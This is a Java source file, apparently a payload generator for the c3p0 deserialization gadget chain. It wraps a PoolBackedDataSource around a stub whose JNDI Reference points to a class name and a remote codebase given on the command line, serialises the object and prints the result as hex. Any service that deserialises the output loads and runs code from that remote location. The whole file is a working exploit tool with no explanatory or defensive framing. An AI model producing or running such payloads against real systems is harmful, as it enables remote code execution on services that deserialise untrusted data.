import java.io.*;
import java.lang.reflect.*;
import javax.naming.*;
import javax.sql.*;
import java.util.logging.Logger;
import com.mchange.v2.c3p0.PoolBackedDataSource;
import com.mchange.v2.c3p0.impl.PoolBackedDataSourceBase;

public class Gen {
  // Referenceable, NOT Serializable: c3p0's writeObject indirects it through
  // ReferenceIndirector, so the stream carries a javax.naming.Reference.
  public static class Src implements ConnectionPoolDataSource, Referenceable {
    String cls, loc;
    Src(String c, String l){cls=c;loc=l;}
    public Reference getReference(){ return new Reference(cls, cls, loc); }
    public PrintWriter getLogWriter(){return null;} public void setLogWriter(PrintWriter o){}
    public void setLoginTimeout(int s){} public int getLoginTimeout(){return 0;}
    public Logger getParentLogger(){return null;}
    public PooledConnection getPooledConnection(){return null;}
    public PooledConnection getPooledConnection(String u,String p){return null;}
  }
  public static void main(String[] a) throws Exception {
    sun.reflect.ReflectionFactory rf = sun.reflect.ReflectionFactory.getReflectionFactory();
    Constructor<?> oc = Object.class.getDeclaredConstructor();
    PoolBackedDataSource b = (PoolBackedDataSource) rf.newConstructorForSerialization(PoolBackedDataSource.class, oc).newInstance();
    Field f = PoolBackedDataSourceBase.class.getDeclaredField("connectionPoolDataSource");
    f.setAccessible(true);
    f.set(b, new Src(a[0], a[1]));
    ByteArrayOutputStream bo = new ByteArrayOutputStream();
    new ObjectOutputStream(bo).writeObject(b);
    StringBuilder sb=new StringBuilder(); for(byte x: bo.toByteArray()) sb.append(String.format("%02x",x));
    System.out.println(sb);
  }
}
